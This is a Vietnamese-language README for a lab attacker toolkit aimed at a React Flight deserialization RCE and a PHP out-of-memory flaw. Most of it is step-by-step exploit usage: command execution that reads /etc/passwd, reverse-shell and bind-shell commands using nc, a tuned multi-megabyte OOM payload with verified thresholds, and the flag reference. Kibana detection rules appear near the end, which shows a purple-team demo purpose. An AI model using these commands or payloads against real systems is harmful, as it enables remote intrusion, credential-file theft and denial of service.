# Attacker toolkit — hướng dẫn dùng 2 file khai thác

2 file này là bộ attacker toolkit **từ máy của bạn (máy attacker)** — không cần
SSH, không cần portal, không cần nút bấm. Chỉ cần network có thể truy cập target.

> ⚠️ **Chỉ dùng trong lab cách ly.** Tấn công ngoài lab là vi phạm pháp luật.

## 1. Hai file

| File | CVE | Payload type | Target |
|---|---|---|---|
| `react2shell.py` | CVE-2025-55182 (React) | Flight deserialization → **RCE thật** | Node endpoint (`:4001/action`) |
| `php2shell.py` | CVE-2026-109618 (PHP) | OOM → PHP abort → **pre-condition RCE** | PHP endpoint (`:8082/index.php`) |

## 2. Chuẩn bị (một lần)

Trên máy attacker, cần Python 3.8+. Cả 2 file đều **không có dependency bên ngoài** —
chỉ dùng module chuẩn (`http.client`, `json`, `ssl`...).

Trên target, lab phải đang chạy:
```bash
# check từ bên ngoài (không cần SSH)
curl -s http://10.1.50.20:4001/status
curl -s http://10.1.50.20:8082/index.php
```

---

## 3. react2shell.py — CVE-2025-55182 (React RCE thật)

### 3.1 Recon — check app type / RSC hint

```powerline
python react2shell.py --target http://10.1.50.20:4001/action --recon
```

Output:
```text
BƯỚC 1 — RECON
[+] HTTP 404
    Content-Type: ?                   ← POST mới xử lý, GET trả 404
    X-Powered-By: n/a
    body size: 9 bytes
Hints:
   (không thấy hint rõ ràng — thử POST /action và xem response)
```

**Giá trị:** chỉ với recon bạn đã biết đây là endpoint Flight.

### 3.2 RCE chạy lệnh (stdout nằm server-side)

```powerline
python react2shell.py --target http://10.1.50.20:4001/action --cmd "id; hostname; cat /etc/passwd"
```

Output:
```text
[*] POST http://10.1.50.20:4001/action (853 bytes)
[!] Connection hang / timeout — EXPECTED (gadget chiếm thenable)
```

**Chú ý: connection treo là EXPECTED** — gadget chiếm `thenable`, `decodeReply()`
không resolve. Đừng nghĩ nó fail. **Output nằm trên server**, xem bằng KQL.

### 3.3 Verify stdout bằng Elastic

```powerline
python react2shell.py --es --kw "__EXEC_CMD__" --since 15
```

Output:
```text
Hits: 8
  2026-12-04T20:21:02.554+07:00 | ds=system.syslog | __EXEC_CMD__: id; hostname
  ...
```

Hoặc tìm stdout cụ thể:
```powerline
python react2shell.py --es --kw "cat secret.txt" --since 15
```

### 3.4 REVERSE SHELL — chiếm interactive shell

**Terminal A (attacker) — mở listener trước:**
```bash
nc -lvnp 4444
```

**Terminal B (attacker) — fire reverse shell:**
```powerline
python react2shell.py --target http://10.1.50.20:4001/action --shell 10.1.60.2:4444
```
Nhấn Enter khi prompt → connection về và shell chạy interactive.

**Terminal A sẽ hiện:**
```text
Connection from 10.1.50.20
uid=33(www-data) gid=33(www-data)
whoami
www-data
```

**Verify Elastic:**
```powerline
python react2shell.py --es --kw "reverse shell" --since 30
```

### 3.5 BIND SHELL — khi victim không route ngược về attacker

Reverse shell chỉ hoạt động khi **victim kết nối được về máy attacker**. Nếu victim
(như webserver 10.1.50.x) ở mạng không route ngược về subnet của bạn (10.0.145.x),
kết nối về sẽ bị rớt — dùng bind shell thay thế:

```powerline
python react2shell.py --target http://10.1.50.20:4001/action --bindshell 4445
```

Payload khiến victim mở listener trên port chỉ định (dùng `nc` hoặc FIFO bash).
Sau đó từ máy attacker:

```bash
nc 10.1.50.20 4445
id; hostname; cat /etc/passwd
```

Shell interactive ngay trên victim. Lưu ý: listener `nc -l` chỉ nhận **1 kết nối** —
nếu test chạm vào thì bắn lại `--bindshell` với port mới rồi connect ngay.

**Detect:** auditd bắt `nc`/`bash -i` được spawn bởi `node`, và socket LISTEN
trên port lạ do www-data mở — hành vi web server không bao giờ có (rule T5/T8).

---

## 4. php2shell.py — CVE-2026-109618 (PHP OOM pre-condition)

### 4.1 Recon — check PHP version / limits

```powerline
python php2shell.py --target http://10.1.50.20:8082/index.php --recon
```

### 4.2 OOM attack (mặc định 400k headers/part, đủ ngưỡng OOM)

```powerline
python php2shell.py --target http://10.1.50.20:8082/index.php
```

Output:
```text
[*] Payload size: 38,236,721 bytes
[+] HTTP 503
    <title>503 Service Unavailable</title>
✅ HTTP 503 — PHP OOM trong php_request_startup().
   → mod_php: pre-condition RCE. FPM: worker abort.
```

**Tune ngưỡng:**
```powerline
python php2shell.py --target ... --oom 600000          # nhiều header hơn
python php2shell.py --target ... --oom 100000           # nhỏ hơn (không đủ OOM)
python php2shell.py --target ... --parts 3 --empties 400  # 3 parts, 400 empty files
```

### 4.3 Verify Fatal OOM signature

```powerline
python php2shell.py --es --kw "Allowed memory size" --since 30
```

Output:
```text
Hits: 13
  2026-12-04T20:33:29.521+07:00 | [04-Dec-2026 13:33:29 UTC] PHP Fatal error:
  Allowed memory size of 16777216 bytes exhausted (tried to allocate 4096 bytes)
  in Unknown on line 0
```

⚠️ **Đây LÀ chữ ký của CVE-2026-109618** (vị trí `Unknown on line 0` = pre-app code).

---

## 5. Ngưỡng OOM đã verify (để demo không nhầm)

| Headers/part | Payload | OOM | Kết quả |
|---|---|---|---|
| 10k | 460 KB | ❌ | HTTP 200, peak 2MB |
| 40k | 1.9 MB | ❌ | HTTP 200, peak ~14 MB |
| 100k | 4.7 MB | ❌ | HTTP 200 (Apache forward không đủ) |
| **400k** | **19 MB** | **✅** | **HTTP 503, Fatal in Unknown on line 0** |

→ Nếu demo không thấy Fatal, tăng `--oom` lên 600000.

---

## 6. KQL đầy đủ cho Kibana Discover

**PHP2Shell:**
```text
message: "Allowed memory size" and message: "Unknown on line 0"
```

**React2Shell:**
```text
message: "__EXEC_CMD__" or message: "__PWN_BEGIN__"
```

**Tổng hợp:**
```text
(message: "__EXEC_CMD__") or (message: "__PWN_BEGIN__") or
(message: "Allowed memory size" and message: "Unknown on line 0")
```

---

## 7. Table các mode / flags

### react2shell.py
```text
  --target        URL Flight endpoint          (required)
  --recon         GET để check app type
  --cmd <shell>   chạy 1 lệnh shell (không interactive)
  --shell IP:PORT reverse shell tới máy attacker
  --bindshell PORT bind shell (victim nghe PORT, attacker nc vào) — dùng khi
                   mạng victim không route ngược về attacker
  --shell-bin /bin/bash     (default)
  --es --kw ...   query Elastic keyword
  --since N       minutes lookback (default 60)
  --size N        max records (default 10)
  --timeout N     HTTP timeout giây (default 12)
```

### php2shell.py
```text
  --target        URL PHP endpoint            (required)
  --recon         GET để check PHP/limits
  --oom N         #headers/part (default 400k, đủ OOM)
  --parts N       #parts (default 2)
  --empties N     #empty file controls/part (default 200)
  --nest N        nested depth (default 4)
  --es --kw ...   query Elastic keyword (default "Allowed memory size")
  --since N       minutes lookback (default 60)
  --size N        max records (default 10)
  --es-user / --es-pass / --es-host  Elastic credential
  --timeout N     HTTP timeout giây (default 180)
```

---

## 8. Detection rules trong Kibana Security

Tự động cảnh báo khi bạn chạy attack — xem
[DETECTION-RULES.md](DETECTION-RULES.md). 9 rule đã cài:

| Rule | KQL | Detect |
|---|---|---|
| T0 | POST, không phải metricbeat | Recon POST large |
| T1 | POST → 503 | PHP OOM pre-condition |
| T2 | "Allowed memory size" + "Unknown on line 0" | PHP Fatal signature |
| T3 | POST `/action` | React Flight endpoint |
| T4 | `message: "__EXEC_CMD__"` | RCE command input |
| T5 | `message: "__PWN_BEGIN__"` | RCE output |
| T6 | auditd EXECVE + www-data | syscall execve |
| T7 | EXECVE + secret/shadow/.env/passwd | Sensitive file access |
| T8 | EXECVE + bash/sh/nc/python | Reverse shell attempt |

**Tất cả đều hoạt động.** Sau khi bạn chạy 1 attack từ máy attacker:
- T4 trigger ngay (RCE command input)
- T5 trigger ngay (RCE output)
- T1/T2 trigger ngay (PHP OOM)
- Alert trong tab **Security → Alerts**, severity Critical/High

---

## 9. Truy cập Kibana để verify từ GUI

`http://10.1.10.10:5601` → Discover → data view `logs-*` → time range Last 24h →
paste query ở mục 6.

**Field mapping:**
- `user_agent.original` — field `keyword`, tìm exact string (dùng wildcard nếu cần)
- `message` — field text/phrase, search substring OK
- `data_stream.dataset` — value: `apache.access`, `apache.error`, `system.syslog`

---

## 10. Ghi nhớ — phân biệt 2 file toolkit

| File | Payload | Kết quả |
|---|---|---|
| `react2shell.py` | 5-field Flight (1KB body) | **RCE thật** — stdout về journald (Elastic có) |
| `php2shell.py` | 19MB multipart body | **Pre-condition RCE** — PHP chết trong parse |
